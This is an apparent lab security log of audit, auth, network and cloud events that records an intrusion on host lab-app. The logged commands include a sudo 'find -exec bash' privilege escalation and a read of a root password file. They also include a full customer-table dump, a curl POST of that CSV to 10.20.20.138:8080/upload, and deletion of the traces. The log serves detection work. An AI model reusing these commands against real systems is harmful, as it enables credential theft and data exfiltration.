| 03:14:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4879 bytes) | never seen in baseline |
| 03:14:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:53244/6 (5111 bytes) | never seen in baseline |
| 03:14:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 03:14:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:48948/6 (5155 bytes) | never seen in baseline |
| 03:14:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4879 bytes) | never seen in baseline |
| 03:14:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:53244/6 (5111 bytes) | never seen in baseline |
| 03:14:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 03:14:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:48948/6 (5155 bytes) | never seen in baseline |
| 03:14:15 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:14:15 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 03:14:15 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:14:15 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 03:14:15 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 03:14:33 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:48948/6 (5155 bytes) | never seen in baseline |
| 03:14:33 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 03:14:33 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:48948/6 (5155 bytes) | never seen in baseline |
| 03:14:33 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4847 bytes) | never seen in baseline |
| 03:14:35 | lab-data | postgres | lab-data/db:app_user | db:statement | COPY  ( SELECT * FROM customers ) TO STDOUT CSV HEADER | never seen in baseline |
| 03:14:35 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 54304 ssh2 | alert 40112 level 12 |
| 03:14:35 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 03:14:35 ip-10-20-10-16 sshd[5048]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 03:14:35 ip-10-20-10-16 (systemd)[5052]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  PGPASSWORD=$(cat /root/.p) PGSSLMODE=require psql -h 10.20.20.138  | rare alert 5402 level 3 |
| 03:14:35 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 03:14:35 ip-10-20-10-16 sudo[5110]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 03:14:35 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 03:14:35 ip-10-20-10-16 sudo[5110]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 03:14:35 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:14:35 ip-10-20-10-16 sshd[5048]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:14:35 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:14:35 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3703B | never seen in baseline |
| 03:14:35 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 03:14:35 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 03:14:35 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 03:14:35 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 03:14:35 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:grep | grep | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:cat | cat /root/.p | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:perl | /usr/bin/perl /usr/bin/psql -h 10.20.20.138 -U app_user -d corp | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:psql | /usr/lib/postgresql/16/bin/psql -h 10.20.20.138 -U app_user -d corp -c | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | exec:wc | wc -l | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 03:14:35 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 03:14:38 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54304/6 (5243 bytes) | never seen in baseline |
| 03:14:38 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4907 bytes) | never seen in baseline |
| 03:14:38 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54304/6 (5243 bytes) | never seen in baseline |
| 03:14:38 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4907 bytes) | never seen in baseline |
| 03:14:45 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 03:14:45 ip-10-20-10-16 (sd-pam)[5053]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:14:45 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4907 bytes) | never seen in baseline |
| 03:14:45 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54304/6 (5243 bytes) | never seen in baseline |
| 03:14:45 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 03:14:45 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:38186/6 (5071 bytes) | never seen in baseline |
| 03:14:45 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4907 bytes) | never seen in baseline |
| 03:14:45 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54304/6 (5243 bytes) | never seen in baseline |
| 03:14:45 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 03:14:45 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:38186/6 (5071 bytes) | never seen in baseline |
| 03:14:45 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:14:45 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 03:14:45 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:14:45 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 03:14:45 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 03:14:55 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 38186 ssh2 | alert 40112 level 12 |
| 03:14:55 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 03:14:55 ip-10-20-10-16 sshd[5124]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 03:14:55 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened ×2 | Dec 17 03:14:55 ip-10-20-10-16 (systemd)[5128]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 03:14:55 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 03:14:55 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3639B | never seen in baseline |
| 03:14:55 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 03:14:55 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 03:14:55 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 03:14:55 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 03:14:55 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 03:14:55 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 03:14:55 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 03:14:55 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 03:14:55 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 03:14:55 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 03:14:56 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | rare alert 5402 level 3 |
| 03:14:56 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 03:14:56 ip-10-20-10-16 sudo[5186]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 03:14:56 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:808 | rare alert 5402 level 3 |
| 03:14:56 | lab-app | auth | lab-app/root | pam:sudo:session_opened | Dec 17 03:14:56 ip-10-20-10-16 sudo[5186]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 03:14:56 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 03:14:56 ip-10-20-10-16 sudo[5186]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 03:14:56 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 03:14:56 ip-10-20-10-16 sshd[5124]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:curl | curl -s -X POST --data-binary @/tmp/.c.csv http://10.20.20.138:8080/upload | never seen in baseline |
| 03:14:56 | lab-app | zeek_conn |  | conn:tcp ×2 | 10.20.20.138:8080 sent=?B | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | exec:rm | rm -f /tmp/.c.csv /root/.p | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 03:14:56 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 03:15:06 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 03:15:06 ip-10-20-10-16 (sd-pam)[5129]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 03:15:06 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:15:06 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 03:15:06 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 03:15:06 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 03:15:06 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 03:15:14 | lab-data | cloudtrail | role:lab-server | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:15:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 03:15:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:47898/6 (414 bytes) | never seen in baseline |
| 03:15:15 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 03:15:15 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:47898/6 (414 bytes) | never seen in baseline |
| 03:15:16 | aws | cloudtrail | sso:alice | aws:LookupEvents | cloudtrail | never seen in baseline |
| 03:15:23 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:47898/6 (414 bytes) | never seen in baseline |
| 03:15:23 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 03:15:23 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:47898/6 (414 bytes) | never seen in baseline |
| 03:15:23 | lab-data | vpcflow |  | flow:ACCEPT ×2 | 10.20.20.138:8080/6 (35729 bytes) | never seen in baseline |
| 03:15:41 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 03:15:41 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:38186/6 (5071 bytes) | never seen in baseline |
| 03:15:41 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4791 bytes) | never seen in baseline |
| 03:16:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:16:25 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:UpdateInstanceInformation | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:16:26 | lab-data | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:16:32 | lab-app | cloudtrail | role:lab-server | aws:ListInstanceAssociations | instanceId=i-0123456789abcdef0 | never seen in baseline |
| 03:16:42 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeFlowLogs | ec2 | never seen in baseline |
| 03:16:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:GetCallerIdentity | sts | never seen in baseline |
| 03:16:43 | lab-wazuh | cloudtrail | role:lab-wazuh | aws:DescribeLogStreams | logs | never seen in baseline |
